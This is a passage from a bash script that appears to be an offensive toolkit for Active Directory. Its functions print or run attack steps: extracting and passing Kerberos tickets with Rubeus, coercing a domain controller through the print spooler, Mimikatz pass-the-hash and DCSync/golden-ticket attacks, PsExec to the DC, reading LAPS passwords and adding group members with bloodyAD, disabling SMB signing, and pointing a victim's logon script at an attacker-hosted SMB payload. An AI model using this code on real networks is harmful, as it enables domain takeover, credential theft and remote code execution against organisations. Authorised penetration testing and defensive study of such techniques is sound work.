    if [[ -z $target_domain_fqdn ]]; then
        echo "Target domain FQDN is not set"
        return 1
    fi
    echo "\$matched = \$false; \$matched_servicename = \$false; \$counter = 0; Get-Content $ticket_output_filename | ForEach-Object { \
        if (\$matched) {
            \$counter++
            if (\$counter -eq 10) {
                \$_.Trim()
            }
        }
        elseif (\$_ -cmatch \"ServiceName\s+:\s+(.+)\") {
            \$service_name = \$matches[1]
            if (\$service_name -eq \"krbtgt/${target_domain_fqdn^^}\") {
                \$matched_servicename = \$true        
            }
            else {
                \$matched_servicename = \$false
            }
        }
        elseif (\$matched_servicename -and (\$_ -cmatch [regex]::Escape(\"$target_username\"))) {
            \$matched = \$true
        }
    } > $target_username.base64.kirbi.ticket"
    echo "\$ticket = get-content $target_username.base64.kirbi.ticket"
    echo ".\Rubeus.exe ptt /ticket:\$ticket"
}

perform_unconstrained_delegation_windows() {
    if [[ -z "$target_dc" ]]; then
        echo "Target DC must be set for unconstrained delegation."
        return 1
    fi
    if [[ -z "$target_hostname" ]]; then
        echo "Target hostname must be set for unconstrained delegation."
        return 1
    fi
    if [[ -z "$target_domain_fqdn" ]]; then
        echo "Target domain FQDN must be set for unconstrained delegation."
        return 1
    fi
    if [[ -z $domain ]]; then
        echo "Domain must be set for unconstrained delegation."
        return 1
    fi
    echo 'Check access to named pipe'
    echo "dir \\\\$target_dc\pipe\spoolss"
    echo "if (\$env:COMPUTERNAME -eq \"$target_hostname\") {" \
         "Write-Host \"Hostname matches\" }" \
         "else { " \
         "Write-Host \"Hostname does not match. Make sure you are running on the correct host\" }"
    download_rubeus
    download_spoolsample
    download_mimikatz    
    if [[ -z "$ticket_output_filename" ]]; then
        ticket_output_filename="tickets.out"
        echo "Ticket output filename not set, using default: $ticket_output_filename"
    fi
    echo "./Rubeus.exe monitor /interval:5 /nowrap /filteruser:$target_dc\$ /consoleoutfile:$ticket_output_filename"
    echo "./SpoolSample.exe $target_dc $target_hostname"
    echo "\$matched = \$false; \$matched_servicename = \$false; \$counter = 0; Get-Content $ticket_output_filename | ForEach-Object { \
        if (\$matched) {
            \$counter++
            if (\$counter -eq 2) {
                \$_.Trim()
            }
        }
        elseif (\$_ -cmatch \"User\s+:\s+(.+)\") {
            \$user = \$matches[1]
            if (\$user -eq \"${target_dc^^}\$@${target_domain_fqdn^^}\") {
                \$user_matched = \$true        
            }
            else {
                \$user_matched = \$false
            }
        }
        elseif (\$user_matched -and (\$_ -cmatch [regex]::Escape(\"Base64EncodedTicket\"))) {
                \$matched = \$true            
        }
    } > $target_dc.base64.kirbi.ticket"
    echo "\$ticket = get-content $target_dc.base64.kirbi.ticket"
    echo ".\\Rubeus.exe ptt /ticket:\$ticket"
    if [[ -z $mimikatz_log ]]; then
        mimikatz_log="mimikatz.log"
        echo "Mimikatz log not set, using default: $mimikatz_log"
    fi
    if [[ -z $target_dcsync_username ]]; then
        target_dcsync_username="krbtgt"
        echo "Target username not set, using default: $target_dcsync_username"
        perform_golden_ticket_windows
    else
        perform_dcsync_mimikatz
        echo ".\\mimikatz.exe \"privilege::debug\" \"sekurlsa::pth /user:$target_dcsync_username /domain:$target_domain_fqdn /ntlm:\$ntlm_hash /run:powershell.exe\" \"exit\""
    fi
    download_psexec
    echo ".\PsExec.exe -accepteula \\\\$target_dc cmd"

}

perform_constrained_delegation_linux() {
    get_amsi_bypass
    download_powerview    
    echo "Get-DomainUser -TrustedToAuth | foreach-object { \$_.samaccountname; \$_.'msds-allowedtodelegateto'; \$_.useraccountcontrol }"
    run_impacket_constrained_delegation
}

perform_impersonating_authentication_token() {
    download_psexec
    echo 'query user'
    if [[ -z $target_session ]]; then
        target_session=1
        echo "Target session not set, using default: $target_session"
    fi
    if [[ -z $cmd ]]; then
        create_powershell_interactive_shell_memory
    fi
    echo ".\PsExec.exe -accepteula -i $target_session '$cmd'"
}

download_bloody_ad() {
    local url="https://github.com/CravateRouge/bloodyAD/archive/refs/heads/main.zip"
    bloody_dir="bloodyAD"
    download_git_mainzip $url "$bloody_dir"
}

perform_bloody_ad_addmember() {
    download_bloody_ad
    if [[ -z $username ]] || [[ -z $domain ]]; then
        echo "Username not set or domain not set"
        return 1
    fi
    if [[ -z $dc_ip ]]; then
        echo "DC IP not set"
        return 1
    fi
    if [[ -z $target_group ]] || [[ -z $target_user ]]; then
        echo "Target group or target user not set"
        return 1
    fi
    pushd $bloody_dir || return 1
    local command="./bloodyAD.py --host $dc_ip -d $domain -u \"$username\" -p \"$password\" add groupMember \"$target_group\" \"$target_user\""
    echo "$command"
    eval "$command"
    popd || return 1
}

perform_bloody_ad_laps() {
    download_bloody_ad
    if [[ -z $username ]] || [[ -z $domain ]]; then
        echo "Username not set or domain not set"
        return 1
    fi
    if [[ -z $password ]]; then
        echo "Password not set"
        return 1
    fi
    if [[ -z $dc_ip ]]; then
        echo "DC IP not set"
        return 1
    fi
    pushd $bloody_dir || return 1
    local command="./bloodyAD.py --host $dc_ip -d $domain -u \"$username\" -p \"$password\" get search --filter '(ms-mcs-admpwdexpirationtime=*)' --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime"
    echo "$command"
    eval "$command"
    popd || return 1

}

perform_child_to_parent_trust() {
    if [[ -z $username ]] || [[ -z $domain ]] ; then
        echo "Username, domain not set"
        return 1
    fi
    if [[ -z $domain_fqdn ]]; then
        echo "Domain FQDN not set"
        return 1
    fi
    if [[ -z $password ]] && [[ -z $ntlm_hash ]]; then
        echo "Password or NTLM hash not set"
        return 1
    fi   
    if [[ -z $target_dc ]]; then
        echo "Target DC not set"
        return 1
    fi
    if [[ -z $target_domain_fqdn ]]; then
        echo "Target domain FQDN not set"
        return 1
    fi
    if [[ -z $target_trusted_account ]]; then
        echo "Target trusted account not set. Trusted account is usually the domain name minus com, exxample, corp1.com, so corp1\$"
        return 1
    fi
    if [[ -z $target_username ]]; then
        target_username=administrator
        echo "Target username not set, using default: $target_username"
    fi
    echo "Performing child to parent trust with the following parameters:"
    echo "Username: $username"
    echo "Domain: $domain"
    echo "Target DC: $target_dc"
    echo "Target Domain FQDN: $target_domain_fqdn"
    echo "Target Trusted Account: $target_trusted_account"
    echo "Target Username: $target_username"
    perform_golden_ticket

}

perform_forest_to_forest_trust() {
    perform_child_to_parent_trust
}

download_pth_toolkit() {
    local url="https://github.com/byt3bl33d3r/pth-toolkit/archive/refs/heads/master.zip"
    download_git_masterzip $url "pth-toolkit"    
}

enable_smb_anonymous_access() {
    echo "Set-SmbClientConfiguration -EnableInsecureGuestLogons \$true -Force"
    echo "Set-SmbClientConfiguration -RequireSecuritySignature \$false -Force"
    echo "Set-SmbServerConfiguration -RequireSecuritySignature \$false -Force"
}

perform_generic_write_logonscript() {
    if pgrep -f "smbserver" > /dev/null; then
        echo "SMB server is running"
    else
        impacket-smbserver -debug -smb2support share .
        if [[ $? -ne 0 ]]; then
            echo "Failed to start SMB server"
            exit 1
        fi
    fi
    if [[ -z $script_smb_location ]]; then
        local target_architecture="x86"
        build_conpty_exe
        script_smb_location="\\\\$host_ip\\share\\$target_build_dir\\$output_file"
    fi
    download_bloody_ad
    if [[ -z $username ]] || [[ -z $domain ]]; then
        echo "Username not set or domain not set"
        return 1
    fi
    if [[ -z $password ]]; then
        echo "Password not set"
        return 1
    fi
    if [[ -z $dc_ip ]]; then
        echo "DC IP not set"
        return 1
    fi
    if [[ -z $target_username ]]; then
        echo "Target user not set"
        return 1
    fi
    pushd $bloody_dir || return 1
    local command
    if [[ ! -z $bloody_ad_options ]] && [[ $bloody_ad_options == "mstsinitalprogram" ]]; then
        command="./bloodyAD.py --host $dc_ip -d $domain -u \"$username\" -p \"$password\" set object $target_username msTSInitialProgram -v '$script_smb_location'; "
        command+="./bloodyAD.py --host $dc_ip -d $domain -u \"$username\" -p \"$password\" set object $target_username msTSWorkDirectory -v 'C:\\'; "
    else
        command="./bloodyAD.py --host $dc_ip -d $domain -u \"$username\" -p \"$password\" set object $target_username scriptPath -v '$script_smb_location'"
    fi    
    echo "$command"
    eval "$command"
    popd || return 1

}